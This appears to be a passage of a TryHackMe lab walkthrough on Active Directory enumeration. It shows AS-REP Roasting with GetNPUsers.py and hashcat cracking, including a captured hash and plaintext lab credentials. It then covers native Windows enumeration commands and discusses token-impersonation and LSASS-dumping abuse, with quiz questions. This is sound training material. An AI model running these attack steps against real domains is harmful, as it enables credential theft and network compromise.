# adauthenticatedenumeration


# Task 1
Introduction


![Image](images/img1.png)


# Task 2
AS-REP Roasting

Like Kerberoasting, AS-REP Roasting dumps user account hashes that have Kerberos pre-authentication disabled. Unlike Kerberoasting, these users do not need to be service accounts—the only requirement is that the “Do not require Kerberos preauthentication” flag (UF_DONT_REQUIRE_PREAUTH) is set on the user account.

During standard Kerberos authentication, the user’s hash encrypts a timestamp, which the Key Distribution Center (KDC) decrypts to verify the user’s identity. However, if pre-authentication is disabled, the KDC skips this verification step and returns an encrypted AS-REP blob without confirming the user’s identity. This blob can then be captured and cracked offline to recover the user’s password.


## AS-REP Roasting in Two Phases

AS-REP Roasting involves two main steps: enumeration and exploitation. First, identify vulnerable user accounts, then capture and crack the retrieved AS-REP hashes offline.


### Phase 1: Enumeration – Identifying Vulnerable Accounts

In this phase, you identify user accounts within Active Directory that have Kerberos pre-authentication disabled. Accounts without pre-authentication allow anyone on the network to request a Kerberos ticket (specifically an AS-REP) without first proving their identity. As a result, encrypted hashes of the account passwords become exposed and vulnerable to offline attacks.


### Tools Used

Rubeus
(opens in new tab)
(Windows only)

A powerful Windows-based tool designed explicitly for Kerberos-related security testing and enumeration. Rubeus automatically identifies vulnerable accounts and retrieves encrypted AS-REP hashes.

Example Command: Rubeus.exe asreproast

`Rubeus.exe asreproast`This command scans Active Directory, identifies accounts with pre-authentication disabled, and retrieves hashes ready for offline cracking.

Impacket’s GetNPUsers.py
(opens in new tab)
(Linux/Windows)

Impacket provides a flexible Python script (GetNPUsers.py) to enumerate accounts in non-Windows environments. To test for the pre-authentication vulnerability, you must supply a users.txt file containing usernames.

`GetNPUsers.py``users.txt`Example Command: GetNPUsers.py tryhackme.loc/ -dc-ip 10.211.12.10 -usersfile users.txt -format hashcat -outputfile hashes.txt -no-pass

`GetNPUsers.py tryhackme.loc/ -dc-ip 10.211.12.10 -usersfile users.txt -format hashcat -outputfile hashes.txt -no-pass`This command enumerates usernames listed in users.txt and collects AS-REP hashes for vulnerable accounts, saving them in hashes.txt for offline cracking.

`hashes.txt`We will go with the second approach since we don’t have access to an MS Windows machine on this network. We will use the AttackBox to carry out the first phase. Download the attached task file that has the usernames by pressing the Download Task Files button at the top of this task. To get the list of usernames on the AttackBox, the easiest way would be to start the terminal, run cat > users.txt, paste the usernames from the task file, and hit Ctrl + D. This will create the users.txt file for you on the AttackBox. Confirm that the file has already been created using cat users.txt. The two commands are shown below:

`cat > users.txt``cat users.txt`
```text
root@attackbox:~# cat > users.txt
Administrator
Guest
krbtgt
sshd
gerald.burgess
[...]
root@attackbox:~# cat users.txt 
Administrator
Guest
krbtgt
sshd
gerald.burgess
[...]
```

`root@attackbox:~# cat > users.txt
Administrator
Guest
krbtgt
sshd
gerald.burgess
[...]
root@attackbox:~# cat users.txt 
Administrator
Guest
krbtgt
sshd
gerald.burgess
[...]`Secondly, we will run GetNPUsers.py as shown in the terminal below:


```text
root@attackbox:~# GetNPUsers.py tryhackme.loc/ -dc-ip 10.211.12.10 -usersfile users.txt -format hashcat -outputfile hashes.txt -no-pass
Impacket v0.10.1.dev1+20230316.112532.f0ac44bd - Copyright 2022 Fortra

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User sshd doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User gerald.burgess doesn't have UF_DONT_REQUIRE_PREAUTH set
[...]
```

`root@attackbox:~# GetNPUsers.py tryhackme.loc/ -dc-ip 10.211.12.10 -usersfile users.txt -format hashcat -outputfile hashes.txt -no-pass
Impacket v0.10.1.dev1+20230316.112532.f0ac44bd - Copyright 2022 Fortra

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User sshd doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User gerald.burgess doesn't have UF_DONT_REQUIRE_PREAUTH set
[...]`This will dump a hashes.txt file.


### Phase 2: Exploitation – Cracking Password Hashes and Accessing the Network

Once encrypted hashes are obtained in the enumeration phase, the next step involves offline cracking. Recovering valid passwords allows authentication as compromised users, granting further access or privilege escalation within the targeted network.


### Tool Used

Hashcat
(opens in new tab)
(Cross-platform)

Hashcat is a highly efficient, widely used tool for password cracking. For AS-REP hashes specifically, Hashcat uses cracking mode 18200.

Example Command: hashcat -m 18200 hashes.txt wordlist.txt

`hashcat -m 18200 hashes.txt wordlist.txt`Here’s what this command does:

- -m 18200: Specifies the AS-REP Kerberos hash cracking mode.
- hashes.txt: Contains collected hashes from vulnerable accounts.
- wordlist.txt: Your chosen dictionary of possible passwords.

`-m 18200``wordlist.txt`Let’s run hashcat against the dumped hashes.txt file. We will use rockyou.txt, which can be found at /usr/share/wordlists/rockyou.txt. The command will take a couple of minutes to crack the password. The terminal output below shows that the password has been cracked. To keep the fun in the exercise, we have replaced the cracked password with [PASSWORD REDACTED] in the output below:

`hashcat``rockyou.txt``/usr/share/wordlists/rockyou.txt`
```text
root@attackbox:~# hashcat -m 18200 hashes.txt /usr/share/wordlists/rockyou.txt 
hashcat (v6.1.1-66-g6a419d06) starting...
[...]
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344391
* Bytes.....: 139921497
* Keyspace..: 14344384
* Runtime...: 11 secs

$krb5asrep$23$asrepuser1@TRYHACKME.LOC:32015b1273c454cb721c60d716e37751$3a325977d253460b31b693afc82be6e543c7aa01e021b7a23372fe9efb7d8e8fd59b04ab6c6563fc52fe37f11da50b01d642b81be1aae0f0bc7be8a7e0e7c9fc54026ff07564d3c1ff0a200c522b350a4b661b1e6db83dd540de1e0283c3f7915f1d5e95a63edc940f5a9628d0b98d18298e3f4b9e4e0568caa01246d40ec135a2605cc5415e3be8058cb9e32a4d2cecd42073487105a57d2e56b0da356c11d07e105955e83b483173508542c63068f2ee10ee421df11500f9923c10009bd5b7f59bd29720ceef42ae1605cd030fcd7474d3a9a22b3797f550b1652cf367add56a2f64fd2e9ce9fa14156e5e021e:[PASSWORD REDACTED]                                         
[...]
```

`root@attackbox:~# hashcat -m 18200 hashes.txt /usr/share/wordlists/rockyou.txt 
hashcat (v6.1.1-66-g6a419d06) starting...
[...]
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344391
* Bytes.....: 139921497
* Keyspace..: 14344384
* Runtime...: 11 secs

$krb5asrep$23$asrepuser1@TRYHACKME.LOC:32015b1273c454cb721c60d716e37751$3a325977d253460b31b693afc82be6e543c7aa01e021b7a23372fe9efb7d8e8fd59b04ab6c6563fc52fe37f11da50b01d642b81be1aae0f0bc7be8a7e0e7c9fc54026ff07564d3c1ff0a200c522b350a4b661b1e6db83dd540de1e0283c3f7915f1d5e95a63edc940f5a9628d0b98d18298e3f4b9e4e0568caa01246d40ec135a2605cc5415e3be8058cb9e32a4d2cecd42073487105a57d2e56b0da356c11d07e105955e83b483173508542c63068f2ee10ee421df11500f9923c10009bd5b7f59bd29720ceef42ae1605cd030fcd7474d3a9a22b3797f550b1652cf367add56a2f64fd2e9ce9fa14156e5e021e:[PASSWORD REDACTED]                                         
[...]`After Cracking:

Upon successfully cracking hashes, valid plaintext passwords become available. You can now authenticate as these compromised users, request Kerberos tickets, or directly access other network resources.


## Mitigations

- Enforce Kerberos pre-authentication for all user accounts
- Strong, complex passwords slow down offline cracking
- Monitor anomalous AS-REP requests on the KDC


## Key Takeaways

- AS-REP Roasting is a low-noise, unauthenticated Kerberos attack
- Rubeus simplifies discovery on Windows; GetNPUsers.py offers manual control
- Success depends on password strength and proper pre-auth enforcement

What flag must be set on an AD account for it to be vulnerable to AS-REP Roasting?

Which tool automatically identifies roastable users without needing a username list?

What is the Hashcat mode used to crack AS-REP hashes?

What is the password of the user asrepuser1?


# Task 3
Manual Enumeration

This task will focus on manual enumeration using native CMD and PowerShell commands. This will include exploring token privileges, identifying domain and local users (including service accounts), analyzing logged-in sessions, and collecting valuable data from environment variables and the Windows Registry.

So, you’ve landed a shell on a Windows machine and want to discover the environment around you. For those more used to graphical applications, the command line may seem intimidating initially; however, once you learn the essential commands for your objectives, you will enjoy its versatility and power.

Imagine finding yourself in an unfamiliar office building at night; what would you do? With the mindset of a penetration tester (with proper written authorization), you will start your discovery journey. For instance, you might check the name of the office you landed in, look at other offices for nameplates, and check which doors are unlocked. Manual enumeration is the cyber-equivalent: you will check who you are, who else is around, and what doors (privileges) you have keys to.

In a way, you will play detective; you need to figure out where you are and what you can do. In this task, you will use built-in tools, CMD and PowerShell, to gather information as quietly as possible. Since you will be using built-in MS Windows tools, this tactic is known as living off the land (LOTL). Just like attackers, penetration testers often rely on native commands like net to enumerate users, groups, and configurations, often without triggering alarms. In this task, we will walk you through these native commands to map out the system and domain and fulfil our detective role.

`net`
## Who Am I?

The first question any attacker (or philosopher) would ask is: “Who am I?” On a box, that’s the whoami command. To follow along, use the Terminal on the AttackBox to ssh into the Workstation with the IP address 10.211.12.20. We will use the following credentials:

`whoami``ssh``10.211.12.20`- Username: asrepuser1
- Password: qwerty123!

`asrepuser1``qwerty123!`Connecting over SSH is shown in the terminal below:


```text
user@tryhackme:~# ssh asrepuser1@10.211.12.20
asrepuser1@10.211.12.20's password: 

Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

tryhackme\asrepuser1@WRK C:\Users\asrepuser1>
```

`user@tryhackme:~# ssh asrepuser1@10.211.12.20
asrepuser1@10.211.12.20's password: 

Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

tryhackme\asrepuser1@WRK C:\Users\asrepuser1>`We just landed on a MS Windows Command Prompt. If your terminal shows tryhackme\asrepuser1, that’s the domain and username you are logged on with; WRK is the hostname. Now, go ahead and run:

`tryhackme\asrepuser1``WRK`
```text
tryhackme\asrepuser1@WRK C:\> whoami
tryhackme\asrepuser1

tryhackme\asrepuser1@WRK C:\>
```

`tryhackme\asrepuser1@WRK C:\> whoami
tryhackme\asrepuser1

tryhackme\asrepuser1@WRK C:\>`This command will output the current user’s username and domain, if applicable. In other words, if you see a domain name before the slash, you know that you are on a domain account, for example, DomainName\DomainUser. On the other hand, if you see a computer name, this would indicate a local user account, such as ComputerName\LocalUser.

`DomainName\DomainUser``ComputerName\LocalUser`To learn about the account’s groups and privileges, we can use whoami /all. This command will output a detailed page containing the account’s Security Identifier (SID), group memberships, and account privileges.

`whoami /all`
```text
tryhackme\asrepuser1@WRK C:\> whoami /all

USER INFORMATION
----------------

User Name            SID
==================== ============================================
tryhackme\asrepuser1 S-1-5-21-1966530601-3185510712-10604624-1641

GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ==================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
[...]

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
[...]
```

`tryhackme\asrepuser1@WRK C:\> whoami /all

USER INFORMATION
----------------

User Name            SID
==================== ============================================
tryhackme\asrepuser1 S-1-5-21-1966530601-3185510712-10604624-1641

GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ==================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
[...]

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
[...]`This command returns a trove of information: your user SID, your group memberships, and the privileges your account has. By checking your group memberships, you can check whether you are in interesting groups, such as the local Administrators, Domain Users, or a special group, such as Backup Operators. If you are so lucky, you might land in an account belonging to the Domain Admins; however, this means the target is very insecurely configured. Either way, the group information provides much context to help you understand what your account can do.

For example, you might see things like SeChangeNotifyPrivilege, which all users have, and more interesting ones like SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege if you’re running under a service account or high-privilege context.

Why is this important? Some privileges can hold the keys to the kingdom. For instance, after authentication, SeImpersonatePrivilege lets your account impersonate other logged-in users. From an attacker’s perspective, this is huge. An account with SeImpersonatePrivilege can potentially trick the system into giving you a SYSTEM shell via token impersonation exploits. For instance, the “potato” attacks leverage SeImpersonatePrivilege or similar permissions to impersonate a token of a higher-privileged account.

`SeImpersonatePrivilege`
### Privileges

Let’s list some high privileges that can be pivotal in planning your next steps. The most interesting privileges to check for are:

- SeImpersonatePrivilege: As mentioned already, this privilege allows a process to impersonate the security context of another user after authentication. The “potato” attack revolves around abusing this privilege.
- SeAssignPrimaryTokenPrivilege: This privilege permits a process to assign the primary token of another user to a new process. It is used in conjunction with the SeImpersonatePrivilege privilege.
- SeBackupPrivilege: This privilege lets users read any file on the system, ignoring file permissions. Consequently, attackers can use it to dump sensitive files like the SAM or SYSTEM hive.
- SeRestorePrivilege: This privilege grants the ability to write to any file or registry key without adhering to the set file permissions. Hence, it can be abused to overwrite critical system files or registry settings.
- SeDebugPrivilege: This privilege allows the account to attach a debugger to any process. As a result, the attacker can use this privilege to dump memory from LSASS and extract credentials or even inject malicious code into privileged processes.

In brief, whoami /all informs you of your current power, be it due to group memberships or due to privileges. It is essential to note your findings as this tells your starting point.


## System and Domain Information

Now that you have learned who you are, it is time to find out about the system you’re on. Some burning questions are: Is this machine part of an Active Directory domain? What is its hostname? What domain or workgroup is it in?

Let’s start with some basic commands. The following will help you learn about where you have “landed”:

- hostname
- systeminfo (requires administrator privileges)
- set

`hostname``systeminfo``set`As the name implies, hostname prints the computer’s hostname. In many cases, the hostname can give you a hint about the role of the server. For instance, in many companies, it is not uncommon to see terms such as dc in the names of domain controllers and pc followed by digits as the names of computers joined to the domain.

`dc``pc`On the other hand, systeminfo displays a wealth of computer information from the OS version to the installed hotfixes and passes through the domain or workgroup information. This information can be pretty valuable for penetration testers. Hint: You can filter the output using systeminfo | findstr /B "OS" to learn the OS name and version, while systeminfo | findstr /B "Domain" will return the name of the domain if it is part of an Active Directory.

`systeminfo | findstr /B "OS"``systeminfo | findstr /B "Domain"`Finally, we should not forget the information that can be discovered in environment variables. Just run set, and you will be presented with a non-trivial list of variables showing various information from the user’s home directory to the user's domain. You should note that the USERDOMAIN is set to the computer name unless the computer is joined to a domain. If you are on a PowerShell prompt, use Get-ChildItem Env: or simply dir env: instead of set.

`USERDOMAIN``Get-ChildItem Env:``dir env:`
## Enumerating Users and Groups with NET commands (CMD)

So far, you know who you are on the host and who is (or isn’t) part of a particular domain. Furthermore, you know that your account belongs to certain groups and has specific privileges. It is time to discover more information about the domain itself; it is time to enumerate users and groups.

NET is a suite of commands for viewing and managing networked resources, and they run on the good old command prompt. Being present on every MS Windows system makes mastering them extremely useful and wise. There is a high chance that using NET will spare you from setting up new tools to gather information about the users, computers, groups, and other domain information. Even advanced adversaries use these for reconnaissance because they blend in with regular admin activity. Running NET HELP shows you all the available commands.

`NET``NET HELP`
```text
C:\> net help
The syntax of this command is:

NET HELP
command
     -or-
NET command /HELP

  Commands available are:

  NET ACCOUNTS             NET HELPMSG              NET STATISTICS
  NET COMPUTER             NET LOCALGROUP           NET STOP
  NET CONFIG               NET PAUSE                NET TIME
  NET CONTINUE             NET SESSION              NET USE
  NET FILE                 NET SHARE                NET USER
  NET GROUP                NET START                NET VIEW
  NET HELP

  NET HELP NAMES explains different types of names in NET HELP syntax lines.
  NET HELP SERVICES lists some of the services you can start.
  NET HELP SYNTAX explains how to read NET HELP syntax lines.
  NET HELP command | MORE displays Help one screen at a time.
```

`C:\> net help
The syntax of this command is:

NET HELP
command
     -or-
NET command /HELP

  Commands available are:

  NET ACCOUNTS             NET HELPMSG              NET STATISTICS
  NET COMPUTER             NET LOCALGROUP           NET STOP
  NET CONFIG               NET PAUSE                NET TIME
  NET CONTINUE             NET SESSION              NET USE
  NET FILE                 NET SHARE                NET USER
  NET GROUP                NET START                NET VIEW
  NET HELP

  NET HELP NAMES explains different types of names in NET HELP syntax lines.
  NET HELP SERVICES lists some of the services you can start.
  NET HELP SYNTAX explains how to read NET HELP syntax lines.
  NET HELP command | MORE displays Help one screen at a time.`In the examples below, we should note that although we can run these commands on Windows PowerShell, we are using the Command Prompt, cmd.exe; moreover, the account used is authenticated as a domain user.

`cmd.exe`
### Domain Users

First, try listing all the users in the domain using net user /domain. An example output is shown below. The list of users is long, so we only show the first two lines.

`net user /domain`
```text
C:\> net user /domain
The request will be processed at a domain controller for domain tryhackme.loc.

User accounts for \\DC.tryhackme.loc

-------------------------------------------------------------------------------
Administrator            asrepuser1               barbara.jones
daniel.turner            danielle.ali             danielle.lee
[...]
The command completed successfully.
```

`C:\> net user /domain
The request will be processed at a domain controller for domain tryhackme.loc.

User accounts for \\DC.tryhackme.loc

-------------------------------------------------------------------------------
Administrator            asrepuser1               barbara.jones
daniel.turner            danielle.ali             danielle.lee
[...]
The command completed successfully.`It should be noted that using net user will query the computer for local accounts and list them, while net user /domain will query the domain controller for a list of domain user accounts. Because the latter will list every user account in the Active Directory, this can take quite a long time, depending on the company’s size. Furthermore, the list can help discover interesting targets such as BackupAdmin.

`net user``BackupAdmin`From here, getting more information about any user account would be easy using net user <username> /domain. This command will return the full name, account status (active or inactive), information about the password, group memberships, and last logon time. The output gives you a good idea about the target account permissions and whether they are being used. An example is shown in the terminal below:

`net user <username> /domain`
```text
C:\> net user daniel.turner /domain
The request will be processed at a domain controller for domain tryhackme.loc.

User name                    daniel.turner
Full Name                    Daniel Turner
Comment
User's comment
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            30/04/2025 15:17:22
Password expires             11/06/2025 15:17:22
Password changeable          01/05/2025 15:17:22
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script
User profile
Home directory
Last logon                   Never

Logon hours allowed          All

Local Group Memberships
Global Group memberships     *Domain Users         *Internet Access
The command completed successfully.
```

`C:\> net user daniel.turner /domain
The request will be processed at a domain controller for domain tryhackme.loc.

User name                    daniel.turner
Full Name                    Daniel Turner
Comment
User's comment
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            30/04/2025 15:17:22
Password expires             11/06/2025 15:17:22
Password changeable          01/05/2025 15:17:22
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script
User profile
Home directory
Last logon                   Never

Logon hours allowed          All

Local Group Memberships
Global Group memberships     *Domain Users         *Internet Access
The command completed successfully.`
### Domain Groups

Now that you have listed the domain user accounts and have more information about any account you choose, it is time to list all domain groups. The domain groups can be displayed using net group /domain:

`net group /domain`
```text
C:\> net group /domain
The request will be processed at a domain controller for domain tryhackme.loc.


Group Accounts for \\DC.tryhackme.loc

-------------------------------------------------------------------------------
*Cloneable Domain Controllers
*DnsUpdateProxy
*Domain Admins
*Domain Computers
*Domain Controllers
*Domain Guests
*Domain Users
*Enterprise Admins
*Enterprise Key Admins
*Enterprise Read-only Domain Controllers
*Group Policy Creator Owners
*HR Share RW
*Internet Access
*Key Admins
[...]
The command completed successfully.
```

`C:\> net group /domain
The request will be processed at a domain controller for domain tryhackme.loc.


Group Accounts for \\DC.tryhackme.loc

-------------------------------------------------------------------------------
*Cloneable Domain Controllers
*DnsUpdateProxy
*Domain Admins
*Domain Computers
*Domain Controllers
*Domain Guests
*Domain Users
*Enterprise Admins
*Enterprise Key Admins
*Enterprise Read-only Domain Controllers
*Group Policy Creator Owners
*HR Share RW
*Internet Access
*Key Admins
[...]
The command completed successfully.`The command above outputs every domain group; however, we omitted several lines to keep the output tidy. Some of the most interesting domain groups are:

- Domain Admins and Administrators can hold the keys to the whole Active Directory
- Enterprise Admins play a key role in a multi-domain forest
- Server Operators and Backup Operators are privileged built-in accounts that are worth inspecting
- Any group with “Admin” in its name (e.g., “SQL Admins”) could be worth targeting.

Generally, any group with “Admin” in its name is worth checking.

The Domain Controllers and Domain Computers contain machine accounts. We can discover the names of the computers on the domain by using net group <Group Name> / domain. For example, the net group "Domain Computers" /domain will return all the computer accounts that exist in the domain. Note that machine accounts end with $, for example DESKTOP-ACCT05$.

`net group <Group Name> / domain``net group "Domain Computers" /domain``$``DESKTOP-ACCT05$`You can use the same syntax to list the members of any user group as well. For example, net group "Domain Admins" /domain will show you all the accounts that belong to the Domain Admins group.

`net group "Domain Admins" /domain`If you want to check the local groups, you can list all the local groups using net localgroup. The terminal below shows an example output.

`net localgroup`
```text
C:\> net localgroup

Aliases for \\WRK

-------------------------------------------------------------------------------
*Access Control Assistance Operators
*Administrators
*Backup Operators
*Certificate Service DCOM Access
*Cryptographic Operators
*Device Owners
*Distributed COM Users
*Event Log Readers
[...]
*Remote Desktop Users
*Remote Management Users
*Replicator
*Storage Replica Administrators
*System Managed Accounts Group
*Users
The command completed successfully.
```

`C:\> net localgroup

Aliases for \\WRK

-------------------------------------------------------------------------------
*Access Control Assistance Operators
*Administrators
*Backup Operators
*Certificate Service DCOM Access
*Cryptographic Operators
*Device Owners
*Distributed COM Users
*Event Log Readers
[...]
*Remote Desktop Users
*Remote Management Users
*Replicator
*Storage Replica Administrators
*System Managed Accounts Group
*Users
The command completed successfully.`Furthermore, if you want to know the members of a specific local group, such as Administrators, you need to issue net localgroup Administrators. In the example output below, we can see that the Domain Admins belong to the local Administrators group, which is what you would expect.

`Administrators``net localgroup Administrators``Domain Admins`
```text
C:\> net localgroup administrators
Alias name     administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
TRYHACKME\Domain Admins
TRYHACKME\katie.thomas
The command completed successfully.
```

`C:\> net localgroup administrators
Alias name     administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
TRYHACKME\Domain Admins
TRYHACKME\katie.thomas
The command completed successfully.`So far, we have listed the domain users and groups and managed to fetch information about any notable account. As mentioned, net can be used from the Command Prompt and the PowerShell window. For something exclusive to PowerShell, we will cover the ActiveDirectory module and PowerView in a later task.


## Logged-on Users and Sessions

Let’s return to our analogy of suddenly finding yourself in a dark office. One question you might ask is, “Who else is here?”

In computer system terms, we want to find out the users who logged on to a machine, for example, via Remote Desktop (RDP); moreover, some users might have open sessions, but the session is locked. In addition, there might be service accounts running scheduled tasks. All of this information gives us a better idea about the system we are in.

You can run query user, or quser for short, to list users logged on to a machine. The terminal below shows an example output.

`query user``quser`
```text
C:\> quser
 USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
 strategos             console             1  Active          2  16/05/2025 13:28
 administrator         rdp-tcp#0           2  Active          4  16/05/2025 17:50
 administrator         rdp-tcp#1           3  Active          .  16/05/2025 20:32
```

`C:\> quser
 USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
 strategos             console             1  Active          2  16/05/2025 13:28
 administrator         rdp-tcp#0           2  Active          4  16/05/2025 17:50
 administrator         rdp-tcp#1           3  Active          .  16/05/2025 20:32`You can learn that the administrator is logged in over RDP while another user is logged in on the physical console.

Noticing an account with administrator privileges logged on to a machine is a big find. Generally speaking, there is a high chance that we can find their credentials or tokens in memory. Consequently, an attacker would aim to dump LSASS to get their password hash or Kerberos ticket, for instance. Furthermore, the attacker can impersonate their session token provided their account has SeImpersonatePrivilege. In brief, a logged-on admin is a clue that attempting to steal a token or launch Mimikatz can lead to a great reward.

There are other useful commands to gather information about what’s happening on the system activity and who is using it. Note that the following two example commands require elevated privileges to run:

- tasklist displays a list of currently running processes. You can use tasklist /V for verbose task information.
- net session lists the SMB sessions between the computer and other computers on the network. It requires administrator privileges to run.

`tasklist``tasklist /V``net session`
```text
administrator@WRK C:\> tasklist

Image Name                     PID Session Name        Session#    Mem Usage 
========================= ======== ================ =========== ============
System Idle Process              0 Services                   0          8 K
System                           4 Services                   0        160 K
Registry                        84 Services                   0     69,576 K
smss.exe                       272 Services                   0      1,200 K
csrss.exe                      372 Services                   0      5,144 K
wininit.exe                    448 Services                   0      6,740 K
csrss.exe                      456 Console                    1      4,668 K
winlogon.exe                   508 Console                    1     10,008 K
services.exe                   584 Services                   0      9,520 K
lsass.exe                      600 Services                   0     17,924 K
```

`administrator@WRK C:\> tasklist

Image Name                     PID Session Name        Session#    Mem Usage 
========================= ======== ================ =========== ============
System Idle Process              0 Services                   0          8 K
System                           4 Services                   0        160 K
Registry                        84 Services                   0     69,576 K
smss.exe                       272 Services                   0      1,200 K
csrss.exe                      372 Services                   0      5,144 K
wininit.exe                    448 Services                   0      6,740 K
csrss.exe                      456 Console                    1      4,668 K
winlogon.exe                   508 Console                    1     10,008 K
services.exe                   584 Services                   0      9,520 K
lsass.exe                      600 Services                   0     17,924 K`Now that we have learned who else is on the system, we can find users who have logged into the system at least once by checking the C:\Users\ directory for individual users’ folders; every user that has logged on at least once has their home directory created.

`C:\Users\`
## Identifying Service Accounts

Not all accounts are for human users; many are service accounts. Service accounts are local and domain accounts used by applications and services. They usually have privileges just enough to get the job done; however, this might still be high privileges in many cases. As you would expect, service accounts tend to have static passwords that are not likely to expire. If the service account of the backup application has an expired password, the backup will start failing; no one wants that.


### Search Using WMIC

We can use WMIC to gather information about Windows services, including the account for each service. If you run wmic service get, you will get plenty of information about each service; each service’s information is shown in one very long row. You might want to display specific rows, such as the service name and the associated account, using wmic service get Name,StartName as shown below. Please note that we need administrator privileges to run it.

`wmic service get``wmic service get Name,StartName`
```text
administrator@WRK C:\>  wmic service get Name,StartName
Name                                      StartName
AJRouter                                  NT AUTHORITY\LocalService     
ALG                                       NT AUTHORITY\LocalService     
AmazonSSMAgent                            LocalSystem
AppIDSvc                                  NT Authority\LocalService     
Appinfo                                   LocalSystem
AppMgmt                                   LocalSystem
AppReadiness                              LocalSystem
AppVClient                                LocalSystem
AppXSvc                                   LocalSystem
[...]
```

`administrator@WRK C:\>  wmic service get Name,StartName
Name                                      StartName
AJRouter                                  NT AUTHORITY\LocalService     
ALG                                       NT AUTHORITY\LocalService     
AmazonSSMAgent                            LocalSystem
AppIDSvc                                  NT Authority\LocalService     
Appinfo                                   LocalSystem
AppMgmt                                   LocalSystem
AppReadiness                              LocalSystem
AppVClient                                LocalSystem
AppXSvc                                   LocalSystem
[...]`The StartName is the account under which the service runs. The standard accounts are: LocalSystem, NT AUTHORITY\LocalService, NT AUTHORITY\NetworkService, and NT SERVICE\SomeServiceName for those running as virtual service accounts. Occasionally, you might find a service with a domain account, DomainName\username. Such domain accounts are worth investigating as they might be reused elsewhere, or their password may not match the expected password complexity.

`StartName``LocalSystem``NT AUTHORITY\LocalService``NT AUTHORITY\NetworkService``NT SERVICE\SomeServiceName``DomainName\username`If you are using PowerShell, an equivalent of the wmic service get Name,StartName command is Get-WmiObject Win32_Service | select Name, StartName. The output should be similar to the one above. Similarly, this requires administrator privileges.

`Get-WmiObject Win32_Service | select Name, StartName`
```text
PS C:\> Get-WmiObject Win32_Service | select Name, StartName 

Name                                     StartName
----                                     ---------
AJRouter                                 NT AUTHORITY\LocalService   
ALG                                      NT AUTHORITY\LocalService   
AmazonSSMAgent                           LocalSystem
AppIDSvc                                 NT Authority\LocalService   
Appinfo                                  LocalSystem
AppMgmt                                  LocalSystem
AppReadiness                             LocalSystem
AppVClient                               LocalSystem
[...]
```

`PS C:\> Get-WmiObject Win32_Service | select Name, StartName 

Name                                     StartName
----                                     ---------
AJRouter                                 NT AUTHORITY\LocalService   
ALG                                      NT AUTHORITY\LocalService   
AmazonSSMAgent                           LocalSystem
AppIDSvc                                 NT Authority\LocalService   
Appinfo                                  LocalSystem
AppMgmt                                  LocalSystem
AppReadiness                             LocalSystem
AppVClient                               LocalSystem
[...]`Skimming through the list can reveal some interesting accounts you might not know.


### Search Using SC

In addition to wmic, we can enumerate services on a local machine using the sc command. SC is a command-line program that communicates with services and the Service Control Manager.

`wmic``sc`sc query state= all will return all services on a Windows system; however, it requires administrator privileges to run.

`sc query state= all`
```text
administrator@WRK C:\> sc query state= all

SERVICE_NAME: AJRouter
DISPLAY_NAME: AllJoyn Router Service
        TYPE               : 20  WIN32_SHARE_PROCESS
        STATE              : 1  STOPPED
        WIN32_EXIT_CODE    : 1077  (0x435)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0

SERVICE_NAME: ALG
DISPLAY_NAME: Application Layer Gateway Service
        TYPE               : 10  WIN32_OWN_PROCESS
        STATE              : 1  STOPPED
        WIN32_EXIT_CODE    : 1077  (0x435)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
[...]
```

`administrator@WRK C:\> sc query state= all

SERVICE_NAME: AJRouter
DISPLAY_NAME: AllJoyn Router Service
        TYPE               : 20  WIN32_SHARE_PROCESS
        STATE              : 1  STOPPED
        WIN32_EXIT_CODE    : 1077  (0x435)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0

SERVICE_NAME: ALG
DISPLAY_NAME: Application Layer Gateway Service
        TYPE               : 10  WIN32_OWN_PROCESS
        STATE              : 1  STOPPED
        WIN32_EXIT_CODE    : 1077  (0x435)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
